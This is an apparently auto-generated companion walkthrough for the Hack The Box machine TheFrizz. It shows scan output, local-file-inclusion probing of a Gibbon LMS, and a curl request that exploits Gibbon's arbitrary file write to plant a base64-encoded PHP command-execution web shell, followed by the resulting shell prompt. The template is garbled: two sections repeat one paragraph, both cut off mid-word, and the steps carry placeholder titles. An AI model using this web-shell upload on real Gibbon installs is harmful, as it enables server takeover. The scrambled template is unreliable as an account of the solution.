# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2EF8AA57C699428C`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/TheFrizz/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/TheFrizz/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon Page check By click the login button, we can redirect to the login page of the CMS Then we can get the version of this CMS from the bottom of this page Powered by Gibbon v25.0.00 | © Ross Parker 2010-2025 By searching this version of service, we can find a LFI exploit from github Gibbon v25.0.0 - Local File Inclusion - CVE-2023-34598 By following the poc of this exploit, we can also check the gibbon.sql http://frizzdc.frizz.htb/Gibbon-LMS/?q=gibbon.sql And also the version of installed package http://frizzdc.frizz.htb/Gibbon-LMS/?q=/vendor/composer/installed.json In this place, we can find the upload directory, so that means there is a path to upload a file, and also we can use LFI exploit to run the shell script. By searching gibbon edu Arbitrary file writer from google, we can find usd-2023-0025 | Arbitrary File Write https://herolab.usd.de/security-advisories/usd-2023-0025/ F

## Concept

1, Recon Page check By click the login button, we can redirect to the login page of the CMS Then we can get the version of this CMS from the bottom of this page Powered by Gibbon v25.0.00 | © Ross Parker 2010-2025 By searching this version of service, we can find a LFI exploit from github Gibbon v25.0.0 - Local File Inclusion - CVE-2023-34598 By following the poc of this exploit, we can also check the gibbon.sql http://frizzdc.frizz.htb/Gibbon-LMS/?q=gibbon.sql And also the version of installed package http://frizzdc.frizz.htb/Gibbon-LMS/?q=/vendor/composer/installed.json In this place, we can find the upload directory, so that means there is a path to upload a file, and also we can use LFI exploit to run the shell script. By searching gibbon edu Arbitrary file writer from google, we can find usd-2023-0025 | Arbitrary File Write https://herolab.usd.de/security-advisories/usd-2023-0025/ F

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, python, file, openssl, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Apache httpd 2.4.58 (OpenSSL/3.1.3 PHP/8.2.12)
|_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
|_http-title: Did not follow redirect to http://frizzdc.frizz.htb/home/
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-03-18 12:00:43Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: frizz.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: frizz.htb0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
Service Info: Hosts: localhost, FRIZZDC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2025-03-18T12:00:46
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Messa

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
whatweb http://frizzdc.frizz.htb/home/  

http://frizzdc.frizz.htb/home/ [200 OK] Apache[2.4.58], Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12], IP[{target_ip}], JQuery, Modernizr[2.6.2.min], OpenSSL[3.1.3], PHP[8.2.12], Script, Title[Education &mdash; Walkerville Elementary School], X-UA-Compatible[IE=edge]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** And it seems gibbon.sql is not our database, because this string "(00322, 'System Admin', 'composerLockHash', 'Composer Update Required', '', 'fe4abccf405facac24e05de854d764a6')" is the same as in github. Just a dummy file.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
Interesting files from LFI:

./export.php            [Status: 403, Size: 0, Words: 1, Lines: 1, Duration: 519ms]                                                                         
./privacyPolicy.php    [Status: 200, Size: 18991, Words: 7548, Lines: 322, Duration: 2383ms]                                                               
./roleSwitcherProcess.php [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 2997ms]                                                                       
./gibbon.sql            [Status: 200, Size: 511704, Words: 54887, Lines: 8962, Duration: 2001ms]                                                             
./notificationsActionProcess.php [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 3418ms]                                                               
./login.php            [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 3470ms]                                                                         
./passwordReset.php    [Status: 200, Size: 22782, Words: 9545, Lines: 399, Duration: 3377ms]                                                               
./composer.json        [Status: 200, Size: 21471, Words: 8180, Lines: 40

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl -X POST "http://frizzdc.frizz.htb/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php" -H "Host: frizzdc.frizz.htb" --data-urlencode "img=image/png;asdf,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbJ2NtZCddKTsgPz4K" --data-urlencode "path=shell.php" --data-urlencode "gibbonPersonID=0000000001"
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
PS C:\xampp\htdocs\Gibbon-LMS> whoami
frizz\w.webservice

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/TheFrizz/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/TheFrizz/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
